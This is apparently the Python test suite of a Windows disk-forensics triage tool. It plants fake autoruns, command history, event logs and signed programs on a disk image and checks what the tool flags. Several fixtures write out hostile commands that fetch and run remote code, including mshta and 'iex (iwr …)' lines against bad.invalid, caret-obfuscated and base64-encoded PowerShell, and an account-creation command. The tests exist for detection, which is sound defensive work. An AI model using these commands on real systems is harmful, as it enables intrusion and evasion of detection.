        copied = clock.stamp(2021)(b"the signature of another program")
        cases = {
            "new.exe": (in_time, "signed"),
            "old.exe": (program("made-up 2", late, stamp=clock.old_stamp(2021), more=clock.chain()), "signed"),
            "none.exe": (program("made-up 3", late), "expired", "ran out, and nothing proves"),
            "late.exe": (program("made-up 4", late, stamp=clock.stamp(2023)), "expired", "was not valid when this was signed"),
            "late-old.exe": (program("made-up 5", late, stamp=clock.old_stamp(2023), more=clock.chain()), "expired", "was not valid when this was signed"),
            "own.exe": (program("made-up 6", late, stamp=own.stamp(2021)), "expired", "nothing proves"),
            "own-old.exe": (program("made-up 7", late, stamp=own.old_stamp(2021), more=own.chain()), "expired", "nothing proves"),
            "vendor.exe": (program("made-up 8", late, stamp=sign["vendor"].stamp(2021)), "expired", "nothing proves"),
            "copied.exe": (program("made-up 9", late, stamp=lambda signed: copied), "expired", "nothing proves"),
            "damaged.exe": (program("made-up 10", late, stamp=lambda signed: fake.der(0xa1, fake.der(0x30, fake.oid("1.3.6.1.4.1.311.3.3.1"), fake.der(0x31, b"\x30\x03abc")))), "expired", "nothing proves"),
            "changed.exe": (in_time.replace(b"made-up", b"MADE-UP"), "changed"),
            "changed2.exe": (program("made-up 11", late).replace(b"made-up", b"MADE-UP"), "changed"),
            "windows.exe": (program("made-up 12", sign["retired"]), "microsoft"),
            "listed.exe": (program("made-up 13"), "expired", "nothing proves"),
        }
        for name, case in cases.items():
            d.write("Users/anna/Downloads/" + name, case[0], 2)
        d.write("Windows/System32/CatRoot/{F750E6C3-38EE-11D1-85E5-00C04FC295EE}/oem2.cat", fake.catalog(late, [fake.program_hash(cases["listed.exe"][0])]))
        d.run()
        ranking = {r["path"].split("\\")[-1]: r for r in d.evidence("file-ranking")}
        for name, case in cases.items():
            self.assertEqual((name, ranking[name]["signature"]), (name, case[1]), ranking[name])
            self.assertIn(case[2] if len(case) > 2 else "", ranking[name]["signer"])
        self.assertEqual([ranking[n]["score"] for n in ("new.exe", "none.exe", "changed.exe", "windows.exe")], [0, 50, 85, 0])

    def test_our_own_files(self):
        """They contain the patterns that they look for. They are recognised by their content, because anyone can use their names."""
        self.assertEqual(own_hashes.update(write=False), [], "Run python3 tests/own_hashes.py")
        script, tests = own_hashes.read("Invoke-ThorTriage.ps1"), own_hashes.read("tests/Test-WindowsTriage.ps1")
        d = self.disk
        log = d.logs["Microsoft-Windows-PowerShell%4Operational"]
        for i, (name, text) in enumerate((("copy.ps1", script), ("tests.ps1", tests), ("Invoke-ThorTriage.ps1", script + "\niex 1"), ("Test-WindowsTriage.ps1", tests + "\niex 1"))):
            d.write("Users/anna/Downloads/" + name, text.replace("\n", "\r\n"), 2)
            for part in range(0, len(text), 15000):
                log.add(4104, {"MessageNumber": part // 15000 + 1, "MessageTotal": 9, "ScriptBlockText": text[part:part + 15000], "ScriptBlockId": "id%d" % i, "Path": "C:\\" + name}, 2, level=3)
        d.run()
        found = [f["target"] for f in d.report["findings"]]
        for name, files, runs in (("copy.ps1", 0, 0), ("tests.ps1", 0, 0), ("Invoke-ThorTriage.ps1", 1, 1), ("Test-WindowsTriage.ps1", 1, 1)):
            self.assertEqual((name, len([x for x in found if x == "C:\\Users\\anna\\Downloads\\" + name]), len([x for x in found if x.startswith("C:\\%s\n" % name)])), (name, files, runs), found)

    def test_files_that_cannot_be_read_are_counted(self):
        """ntfs-3g shows files that Windows compressed as links to nowhere."""
        d = self.disk
        for name, kind in (("Windows/System32/spoolsv.exe", "80000017"), ("Windows/System32/sethc.exe", "80000017"), ("Program Files/Nice/nice.exe", "80000017"),
                           ("Users/anna/Downloads/setup.exe", "80000017"), ("Users/anna/OneDrive/other.exe", "9000101a"), ("Users/anna/AppData/Local/Microsoft/WindowsApps/python.exe", "8000001b")):
            d.windows_files.pop(name, None)
            os.makedirs(os.path.dirname(d.path(name)), exist_ok=True)
            if os.path.lexists(d.path(name)):
                os.unlink(d.path(name))
            os.symlink("unsupported reparse tag 0x" + kind, d.path(name))
        self.assertEqual(d.run(), 2, self.listing())
        notes = {c["check"]: c["detail"] for c in d.report["coverage"] if c["gap"]}
        self.assertEqual(set(notes), {"Windows folder", "File ranking"}, notes)
        self.assertIn("4 programs could not be read, because Windows compressed them", notes["File ranking"])
        self.assertIn("-t ntfs3", notes["File ranking"])
        self.assertIn("1 programs are only in the cloud", d.said)
        self.assertEqual([f for f in d.report["findings"] if f["severity"] != "Low"], [], self.listing())

    def test_changes_that_are_only_in_the_log(self):
        d = self.disk
        d.late[d.person] = lambda r: r.put("Software\\" + CURRENT + "\\Run", {"Late": "mshta.exe https://bad.invalid/late"}, 1)
        self.assertEqual(d.run(), 1)
        self.expect(100, "Suspicious command: Late", "bad.invalid/late")

    def test_history(self):
        d = self.disk
        d.person.put("Software\\" + CURRENT + "\\Explorer\\RunMRU", {"a": "mshta https://bad.invalid/verify # I am not a robot\\1", "b": "notepad\\1", "MRUList": "ab"})
        d.write("Users/anna/AppData/Roaming/Microsoft/Windows/PowerShell/PSReadLine/ConsoleHost_history.txt", "dir\niex (iwr https://bad.invalid/typed)\nnet user bob hunter2 /add\n")
        d.system.put(NOW + "Services\\bam\\State\\UserSettings\\" + ANNA, {"\\Device\\HarddiskVolume3\\Users\\Public\\gone.exe": struct.pack("<QQQ", filetime(2), 0, 0),
                                                                           "\\Device\\HarddiskVolume3\\Program Files\\Nice\\nice.exe": struct.pack("<QQQ", filetime(1), 0, 0)})
        name = codecs.encode("{6D809377-6AF0-444B-8957-A3773F02200E}\\Nice\\nice.exe", "rot13")
        d.person.put("Software\\" + CURRENT + "\\Explorer\\UserAssist\\{CEBFF5CD-ACE2-4F4F-9178-9926F41749EA}\\Count", {name: b"\0" * 60 + struct.pack("<QI", filetime(3), 0)})
        d.programs.put("Root\\InventoryApplicationFile\\x", {"LowerCaseLongPath": "c:\\users\\public\\gone.exe", "FileId": "0000" + "b" * 40})
        self.assertEqual(d.run("--iocs", self.list_of("b" * 40 + ",made-up malware", "name:version.dll")), 1)
        self.expect(90, "ran a command from the Run box", "bad.invalid/verify")
        self.expect(35, "typed a risky command", "bad.invalid/typed")
        self.assertNotIn("hunter2", d.page + str(d.report))
        self.expect(35, "is gone: gone.exe", "SHA1 " + "b" * 40)
        self.expect(95, "On your indicator list (program history)", "C:\\Users\\Public\\gone.exe")
        history = {(r["path"].lower(), r["user"]): r for r in d.evidence("program-history")}
        self.assertEqual(history["c:\\program files\\nice\\nice.exe", "anna"]["how"], "opened, started")

    def test_top_of_the_drive_and_names_on_your_list(self):
        d = self.disk
        d.write("dropped.exe", program("dropped"))
        d.write("pagefile.sys", b"\0" * 4096)
        d.write("Program Files/Nice/Notes for Anna.txt", "text")
        d.write("Windows/System32/odd.cfg", "text")
        self.assertEqual(d.run("--iocs", self.list_of("name:notes for anna.txt,seen elsewhere", "name:ODD.cfg", "name:dropped.exe")), 1)
        self.assertEqual([(r["path"], r["score"]) for r in d.evidence("file-ranking") if r["path"].count("\\") == 1], [("C:\\dropped.exe", 30)])
        self.assertIn("seen elsewhere", self.expect(95, "On your indicator list (file names)", "C:\\Program Files\\Nice\\Notes for Anna.txt")["reason"])
        self.expect(95, "On your indicator list (file names)", "C:\\Windows\\System32\\odd.cfg")
        self.assertEqual(len(d.find("On your indicator list", "C:\\dropped.exe")), 1)     # once, although two checks saw it

    def list_of(self, *lines):
        path = os.path.join(self.disk.top, "list.txt")
        with open(path, "w") as f:
            f.write("\n".join(lines))
        return path

    def test_later_runs_only_show_what_is_new(self):
        d = self.disk
        d.person.put("Software\\" + CURRENT + "\\Run", {"Old": "mshta.exe https://bad.invalid/old"})
        d.run()
        self.assertEqual(subprocess.run([sys.executable, "-I", SCRIPT, "--disk", d.disk, "--output", d.output, "--accept"], stdout=subprocess.DEVNULL).returncode, 0)
        d.person.put("Software\\" + CURRENT + "\\Run", {"New": "mshta.exe https://bad.invalid/new"})
        d.run()
        self.assertTrue(d.find("Suspicious command: New"))
        self.assertFalse(d.find("Suspicious command: Old"))
        self.assertTrue(d.find("1 new: Registry autostart places", "bad.invalid/new"))

    @unittest.skipUnless(shutil.which("mkntfs") and shutil.which("ntfs-3g") and os.path.exists("/dev/fuse"), "needs ntfs-3g")
    def test_a_real_ntfs_disk(self):
        """The same on the file system that Windows uses, mounted read-only with each driver that this Linux has."""
        d = self.disk
        d.write("Users/anna/Downloads/invoice.pdf.exe", program("made-up"), 2)
        d.write("Users/anna/AppData/Roaming/App/tool.exe", program("made-up tool"), 2)
        d.write("Program Files/A long name/short.exe", program("made-up", d.signers["own"]), 2)
        d.person.put("Software\\" + CURRENT + "\\Run", {"App": "C:\\USERS\\ANNA\\appdata\\roaming\\APP\\Tool.EXE", "Short": "C:\\PROGRA~1\\ALONGN~1\\short.exe"})
        d.late[d.person] = lambda r: r.put("Software\\" + CURRENT + "\\Run", {"Late": "mshta.exe https://bad.invalid/late"}, 1)
        d.build()
        image, place = os.path.join(d.top, "disk.img"), os.path.join(d.top, "mounted")
        os.mkdir(place)
        with open(image, "wb") as f:
            f.truncate(96 << 20)

        def do(*command):
            subprocess.run(command, check=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

        def state():
            with open(image, "rb") as f:
                return hashlib.sha256(f.read()).hexdigest()
        do("mkntfs", "-F", "-Q", image)
        try:
            do("ntfs-3g", image, place)
        except subprocess.CalledProcessError:
            self.skipTest("mounting is not allowed here")
        try:
            do("cp", "-a", d.disk + "/.", place)
            os.setxattr(place + "/Users/anna/Downloads/invoice.pdf.exe", "user.Zone.Identifier", b"[ZoneTransfer]\r\nZoneId=3\r\nHostUrl=https://bad.invalid/invoice\r\n")
            os.setxattr(place + "/Users/anna/AppData/Roaming/App/tool.exe", "system.ntfs_attrib_be", struct.pack(">I", 0x22))
            os.setxattr(place + "/Program Files", "system.ntfs_dos_name", b"PROGRA~1")
            os.setxattr(place + "/Program Files/A long name", "system.ntfs_dos_name", b"ALONGN~1")
        finally:
            do("umount", place)
        before, ways = state(), [("ntfs-3g", ("ntfs-3g", "-o", "ro,nosuid,nodev,noexec", image, place))]
        subprocess.run("modprobe ntfs3", shell=True, stderr=subprocess.DEVNULL)
        with open("/proc/filesystems") as f:
            if "ntfs3" in f.read():
                ways.append(("ntfs3", ("mount", "-t", "ntfs3", "-o", "ro,loop,nosuid,nodev,noexec", image, place)))
        print("NTFS drivers on this Linux: " + ", ".join(w[0] for w in ways), file=sys.stderr)
        for driver, command in ways:
            with self.subTest(driver=driver):
                do(*command)
                try:
                    d.start("--disk", place, "--output", d.output, "--max-vt", "0")
                finally:
                    do("umount", place)
                self.assertEqual(before, state())
                self.assertNotIn("mounted writable", d.said)
                self.expect(100, "Suspicious command: Late", "bad.invalid/late")
                reason = self.expect(95, "invoice.pdf.exe")["reason"]
                if driver == "ntfs-3g":  # The other one does not show where a file came from.
                    self.assertIn("came from https://bad.invalid/invoice", reason)
                self.assertIn("starts automatically (autorun); new or changed in the 14 days before this PC was last used; hidden file", self.expect(75, "tool.exe")["reason"])
                self.assertIn("starts automatically (autorun)", self.expect(65, "short.exe", "C:\\Program Files\\A long name\\short.exe")["reason"])

    def test_damaged_disk(self):
        """Attackers control everything on such a disk, so a broken file must only cost its own check."""
        d = self.disk
        d.build()
        dice = random.Random(7)
        for name in ("Windows/System32/config/SAM", "Users/anna/NTUSER.DAT", "Windows/System32/winevt/Logs/Security.evtx", "Windows/AppCompat/Programs/Amcache.hve",
                     "Windows/System32/wbem/Repository/MAPPING1.MAP", "Program Files/Nice/nice.exe", "Windows/System32/CatRoot/{F750E6C3-38EE-11D1-85E5-00C04FC295EE}/oem1.cat"):
            with open(d.path(name), "r+b") as f:
                data = bytearray(f.read())
                for _ in range(200):
                    data[dice.randrange(len(data))] = dice.randrange(256)
                f.seek(0)
                f.write(data)
        d.write("Windows/System32/winevt/Logs/System.evtx", b"ElfFile\0")
        d.write("Users/anna/AppData/Roaming/Microsoft/Windows/Start Menu/Programs/Startup/x.lnk", b"\x4c\0\0\0" + b"\xff" * 100)
        d.start("--disk", d.disk, "--output", d.output, "--max-vt", "0")
        self.assertEqual([c for c in d.report["coverage"] if c["status"] == "FAILED" and c["check"] not in ("Accounts",)], [], d.said)

    def test_damage_belongs_to_the_check_that_met_it(self):
        d = self.disk
        d.write("Users/anna/Downloads/a.exe", program("made-up"))
        d.build()
        name = "Windows/System32/config/SOFTWARE"
        with open(d.path(name), "rb") as f:
            data = f.read()
        at = data.index(b"Uninstall") - 80     # The key that holds the list of installed programs.
        self.assertEqual(data[at + 4:at + 6], b"nk")
        d.write(name, data[:at + 4] + b"\0\0" + data[at + 6:], 1)
        d.start("--disk", d.disk, "--output", d.output, "--max-vt", "0")
        cover = {c["check"]: (c["status"], c["detail"]) for c in d.report["coverage"]}
        self.assertEqual(cover["Services"], ("OK", ""))
        self.assertIn(("PARTIAL", "1 damaged place in C:\\Windows\\System32\\config\\SOFTWARE"), cover.values(), cover)

    def test_no_registry(self):
        d = self.disk
        d.build()
        d.write("Windows/System32/config/SYSTEM", b"nothing")
        done = subprocess.run([sys.executable, "-I", SCRIPT, "--disk", d.disk, "--output", d.output], stdout=subprocess.PIPE, stderr=subprocess.PIPE)
        self.assertEqual(done.returncode, 3)
        self.assertIn(b"The registry on this disk cannot be read", done.stderr)


class PartTests(unittest.TestCase):
    """Single functions."""

    def hive(self, data):
        h = windows.Hive.__new__(windows.Hive)
        h.data, h.name, h.note, h.placed = data, "test", "", set()
        windows.D.damage.clear()
        h.root = windows.Key(h, struct.unpack("<I", data[36:40])[0], "")
        return h

    def test_registry_values(self):
        big = bytes(random.Random(1).randrange(256) for _ in range(40000))
        values = {"text": "hello", "": "default", "number": 7, "list": ["a", "b"], "bytes": b"\1\2\3\4\5", "big": big, "\u4e2d": "wide name", "large": (11, struct.pack("<Q", 1 << 40)),
                  "longer": (4, struct.pack("<2I", 9, 9)), "longest": (11, struct.pack("<2Q", 5, 5)), "short": (4, b"\1\0")}
        r = Registry().put("A\\b", values, 3)
        for i in range(1300):
            r.put("Many\\key%04d" % i, {"n": i})
        h = self.hive(r.bytes())
        self.assertEqual(h.get("a\\B").values(), dict(values, large=1 << 40, longer=9, longest=5, short=b"\1\0"))   # Windows ignores what comes after a number.
        self.assertEqual([k.value("N") for k in h.get("Many").keys()], list(range(1300)))
        self.assertAlmostEqual(h.get("A\\b").time, fake.NOW - 3 * 86400, delta=1)
        self.assertIsNone(h.get("A\\nothing"))
        self.assertEqual(windows.D.damage, {})

    def test_damage_in_the_registry_is_counted(self):
        """What Windows itself would miss there has to be missed out loud."""
        whole = Registry().put("A", {"x": "y", "z": b"0" * 20000}).put("A\\B", {"n": 1}).put("A\\C").bytes()

        def look(where, change):
            data = bytearray(whole)
            data[where:where + len(change)] = change
            h = self.hive(bytes(data))
            found = [(k.name, len(k.values()), sum(len(v) for v in k.values().values() if isinstance(v, bytes))) for a in h.root.keys() for k in [a] + a.keys()]
            return found, windows.D.damage.get("test", 0)
        h = self.hive(whole)
        key = h.get("A")
        lists, values = [4096 + struct.unpack("<I", key.cell[at:at + 4])[0] for at in (28, 40)]
        second = 4096 + struct.unpack("<I", whole[values + 8:values + 12])[0]
        pieces = 4096 + struct.unpack("<I", whole[second + 12:second + 16])[0]
        self.assertEqual(look(0, b""), ([("A", 2, 20000), ("B", 1, 0), ("C", 0, 0)], 0))
        self.assertEqual(look(lists + 4, b"xx"), ([("A", 2, 20000)], 1))                     # The list of keys below A is no list any more,
        self.assertEqual(look(lists + 6, b"\1\0"), ([("A", 2, 20000), ("B", 1, 0)], 1))      # is shorter than A says,
        self.assertEqual(look(lists + 8, whole[lists + 16:lists + 20])[1], 1)                # or names the same key twice.
        self.assertEqual(look(4096 + struct.unpack("<I", whole[lists + 8:lists + 12])[0] + 4, b"\0\0"), ([("A", 2, 20000), ("", 0, 0), ("C", 0, 0)], 1))
        self.assertEqual(look(values, b"\1\0\0\0"), ([("A", 0, 0), ("B", 1, 0), ("C", 0, 0)], 1))
        self.assertEqual(look(second + 4, b"\0\0"), ([("A", 1, 0), ("B", 1, 0), ("C", 0, 0)], 1))
        found, damaged = look(pieces + 4, b"\0\0")                                           # A long value without its pieces.
        self.assertEqual((found[0][2] < 20000, damaged), (True, 1))

    def test_registry_log_formats(self):
        r = Registry().put("A", {"text": "hello"})
        old = r.bytes(12, 11)
        new = r.put("A", {"text": "HELLO"}).bytes(12, 11)
        self.assertEqual([n for n, _ in windows.log_entries(fake.registry_log(old, new, 11))], [11, 12])
        torn = fake.registry_log(old, r.put("A", {"text": "HELLO", "b": "x"}).bytes(12, 11), 11)[:-3]
        self.assertLess(len(list(windows.log_entries(torn))), 2)
        data = bytearray(old)
        self.assertEqual(windows.old_log(fake.old_registry_log(old, new), data), 1)
        self.assertEqual(data[4096:], new[4096:])

    def test_same_rules_as_the_windows_script(self):
        path = os.path.join(os.path.dirname(os.path.abspath(__file__)), "Test-WindowsTriage.ps1")
        with open(path) as f:
            body = f.read()
        lists = {}
        for name in ("bad", "good"):
            block = re.search(r"(?m)^\$%s = @\($(.*?)^\)" % name, body, re.S).group(1)
            lists[name] = [m.group(1).replace("''", "'") if m.group(1) is not None else m.group(2) for m in re.finditer(r"^\s*(?:'((?:[^']|'')*)'|\"([^\"]*)\"),?\s*$", block, re.M)]
        self.assertGreater(min(len(lists["bad"]), len(lists["good"])), 10)
        for command in lists["bad"]:
            self.assertTrue(windows.command_hits(command), command)
        for command in lists["good"]:
            self.assertFalse(windows.command_hits(command), command)
        broken = "breaks up its words, so that a search does not find them"
        self.assertIn(broken, [h[1] for h in windows.command_hits("m^s^h^t^a https://bad.invalid/a")])
        self.assertNotIn(broken, [h[1] for h in windows.command_hits('cmd /c "mshta" "https://bad.invalid/a"')])
        code = base64.b64encode("i`ex (iw`r https://bad.invalid/a.ps1)".encode("utf-16-le")).decode()
        shown = [h[3] for h in windows.command_hits("powershell -enc " + code)]
        self.assertEqual([len(shown), sum(s.endswith(" ... decoded: iex (iwr https://bad.invalid/a.ps1)") for s in shown)], [3, 2])
        start = time.process_time()
        for text in ("a^" * 150000, 'a"' * 150000, "'+'" * 100000, "QUFB" * 75000, "\\" * 300000):
            windows.command_hits(text)
        self.assertLess(time.process_time() - start, 20)
        # The same findings for shortcuts, with the same scores.
        with open(windows.__file__) as f:
            tree = ast.parse(f.read())
        ours, text = set(), lambda node: ast.literal_eval(node.left if isinstance(node, ast.BinOp) else node)
        for function in tree.body:
            if getattr(function, "name", "") in ("judge_shortcut", "judge_link_file"):
                for node in ast.walk(function):
                    if isinstance(node, ast.Tuple) and len(node.elts) >= 4:
                        try:
                            ours.add((str(text(node.elts[-4])), text(node.elts[-3]).replace(" %s", ""), text(node.elts[-1])))
                        except (ValueError, AttributeError):
                            pass    # Not a finding, or one whose score depends on the command.
        with open(os.path.join(os.path.dirname(fake.SCRIPT), "Invoke-ThorTriage.ps1")) as f:
            theirs = set(re.findall(r"& \$say (\d+) ['\"]([^'\"$]+?)(?: \$program)?['\"] ['\"].*?['\"] '(T[\d.]+)'", f.read()))
        ours = {x for x in ours if x[0].isdigit()}
        self.assertGreater(len(ours), 12)
        self.assertEqual({x for x in theirs if "USB" not in x[1]}, ours)   # A disk that is checked from outside has no USB drives.

    def test_registry_that_goes_round_in_circles(self):
        """Each of these keys leads back to the first. Following all of them would take forever."""
        r = Registry()
        for i in range(8):
            r.put("Loop\\Key%d\\End" % i, {"x": i})
        h = self.hive(r.bytes())
        first = struct.unpack("<I", h.cell(struct.unpack("<I", h.root.cell[28:32])[0])[4:8])[0]
        data = bytearray(h.data)
        for k in h.get("Loop").keys():
            struct.pack_into("<I", data, 4096 + struct.unpack("<I", k.cell[28:32])[0] + 4 + 4, first)
        h = self.hive(bytes(data))
        waiting, seen = [h.root], 0
        while waiting:
            waiting += waiting.pop().keys()
            seen += 1
        self.assertEqual((seen, windows.D.damage), (10, {"test": 8}))

    def test_event_made_to_keep_us_busy(self):
        """A layout that uses itself ten times, twenty levels deep."""
        chunk = bytearray(65536)
        use = b"\x0c\x01" + struct.pack("<III", 0, 1024, 0)
        chunk[1024:1024 + 24 + 140] = b"\0" * 20 + struct.pack("<I", 140) + use * 10
        chunk[600:614] = use
        with self.assertRaises(windows.Damaged):
            windows.read_event(bytes(chunk), 600, 700, {}, {1})

    def test_pieces_of_older_events(self):
        """Windows leaves them behind the end of a block. They say nothing about damage, but one inside the block does."""
        log = EventLog().add(104, {"Channel": "one"}).add(104, {"Channel": "two"})
        top = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, top)
        path, whole = os.path.join(top, "log.evtx"), bytearray(log.bytes())
        end = 4096 + len(log.buf)
        last = bytearray(whole[4096 + log.last:end])
        last[-20:-16] = b"\xff" * 4
        last[24 + 4 + 10 + 4:24 + 4 + 10 + 6] = b"\xff\xff"   # A value that is longer than the event.
        for used, bad in ((len(log.buf), 0), (len(log.buf) + len(last), 1)):
            whole[end:end + len(last)] = last
            whole[4096 + 48:4096 + 56] = struct.pack("<II", used, zlib.crc32(whole[4096 + 512:4096 + used]))
            with open(path, "wb") as f:
                f.write(whole)
            events = windows.EventLog(path)
            self.assertEqual([e[2]["Channel"] for e in events.events({104})], ["one", "two"])
            self.assertEqual(events.bad, bad)

    def test_damaged_event_log(self):
        """The rest of the log is still read, and the damage is counted."""
        log = EventLog()
        starts = []
        for name in ("one", "two", "three"):
            log.add(104, {"Channel": name})
            starts.append(4096 + log.last)
        top = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, top)
        whole, path = log.bytes(), os.path.join(top, "log.evtx")
        for change, found, bad in ((lambda b: b, ["one", "two", "three"], 0),
                                   (lambda b: b[:starts[1]] + b"\0" * 8 + b[starts[1] + 8:], ["one", "three"], 1),                  # The second event has no mark,
                                   (lambda b: b[:starts[1] + 4] + b"\xff" * 4 + b[starts[1] + 8:], ["one", "three"], 1),            # or a size that cannot be.
                                   (lambda b: b.replace(b"t\0w\0o\0", b"T\0w\0o\0"), ["one", "Two", "three"], 1),                    # Only one letter was changed.
                                   (lambda b: b[:4096] + b"\0" * 8 + b[4104:], ["one", "two", "three"], 1),                        # The block has no mark.
                                   (lambda b: b[:starts[2]], ["one", "two"], 1),                                                    # The file ends too early,
                                   (lambda b: b[:42] + b"\3" + b[43:], ["one", "two", "three"], 2),                                 # or two of its blocks are missing.
                                   (lambda b: b + b"\0" * 65536, ["one", "two", "three"], 0),                                       # A block that is not used yet.
                                   (lambda b: b + b"x" * 65536, ["one", "two", "three"], 1)):
            with open(path, "wb") as f:
                f.write(change(whole))
            events = windows.EventLog(path)
            self.assertEqual(([e[2]["Channel"] for e in events.events({104})], events.bad), (found, bad))

    def test_what_a_command_starts(self):
        for command, path in (('"C:\\Program Files\\x\\a.exe" /b', "C:\\Program Files\\x\\a.exe"), ("C:\\Program Files\\x\\a.exe -b", "C:\\Program Files\\x\\a.exe"),
                              ("system32\\drivers\\a.sys", "C:\\Windows\\system32\\drivers\\a.sys"), ("\\SystemRoot\\System32\\a.dll", "C:\\Windows\\System32\\a.dll"),
                              ("\\??\\C:\\a\\b.sys", "C:\\a\\b.sys"), ("\\\\?\\C:\\a\\b.exe -x", "C:\\a\\b.exe"), ("\\\\.\\C:\\a\\b.exe", "C:\\a\\b.exe"),
                              ("\\\\localhost\\C$\\a\\b.exe", "C:\\a\\b.exe"), ("\\\\?\\UNC\\127.0.0.1\\c$\\a\\b.exe", "c:\\a\\b.exe"), ("C:/a/b.exe /c", "C:\\a\\b.exe"),
                              ("\\\\?\\GLOBALROOT\\Device\\HarddiskVolume3\\a\\b.exe", "C:\\a\\b.exe"), ("\\\\nas\\a\\b.exe", "\\\\nas\\a\\b.exe"), ("cmd /c x", "C:\\Windows\\System32\\cmd.exe"), ("%windir%\\explorer.exe", "C:\\Windows\\explorer.exe"),
                              ("explorer.exe", "C:\\Windows\\explorer.exe")):
            self.assertEqual(windows.resolve(command), path)
        self.assertIn("C:\\Users\\Public\\x.js", windows.mentioned('wscript.exe //b "C:\\Users\\Public\\x.js" 1'))
        for text in ("wscript.exe C:/Users/Public/x.js", 'wscript.exe "\\\\?\\C:\\Users/Public\\x.js"', "mshta file:///C:/Users/Public/x.js", "rundll32 \\\\127.0.0.1\\C$\\Users\\Public\\x.js,a"):
            self.assertIn("C:\\Users\\Public\\x.js", windows.mentioned(text), text)
        self.assertIn("C:\\A b\\x.js", windows.mentioned('wscript.exe "C:/A b/x.js"'))
        start = time.process_time()
        for text in ("\\\\?\\c:\\" * 30000, "c:\\a " * 40000, "c:/a " * 40000 + '"', '"c:/a' * 40000, "%a%" * 60000):
            windows.mentioned(text)
        self.assertLess(time.process_time() - start, 20)

    def test_secrets_are_hidden(self):
        triage.S.windows = windows
        self.addCleanup(setattr, triage.S, "windows", None)
        for text in ("net user bob hunter2 /add", "net use Z: \\\\pc\\share hunter2 /user:bob", "schtasks /create /rp hunter2 /tn x"):
            self.assertNotIn("hunter2", triage.redact(text))
        self.assertIn("/active:no", triage.redact("net user guest /active:no"))

    def test_broken_files_never_hang(self):
        """Random damage in every format that is read here may only raise an error that the checks expect."""
        dice, signers = random.Random(3), fake.signers()
        registry = Registry().put("A\\B\\C", {"x": "y", "z": b"0" * 20000}).put("A\\D", {"n": 1}).bytes()
        log = EventLog().add(1, {"a": "b"}).add(2, {"c": 3}).bytes()[4096:]
        for sample, read in ((registry, self.walk), (log, self.read_events), (fake.catalog(signers["windows"], [b"1" * 32]), windows.check_signature)):
            for _ in range(300):
                data = bytearray(sample)
                for _ in range(dice.choice((1, 5, 50))):
                    data[dice.randrange(len(data))] = dice.randrange(256)
                try:
                    read(bytes(data))
                except (windows.Damaged, IndexError, ValueError, struct.error, RecursionError):
                    pass

    def walk(self, data):
        waiting, seen = [self.hive(data).root], 0
        while waiting and seen < 1000:
            key = waiting.pop()
            waiting += key.keys()
            key.values()
            seen += 1

    @staticmethod
    def read_events(chunk):
        at = 512
        while chunk[at:at + 4] == b"\x2a\x2a\0\0":
            size = struct.unpack("<I", chunk[at + 4:at + 8])[0]
            if size < 28 or at + size > 65536:
                break
            windows.read_event(chunk, at + 24, at + size - 4, {}, {1, 2})
            at += size


if __name__ == "__main__":
    if os.geteuid() != 0:
        sys.exit("Run this as root.")
    unittest.main()
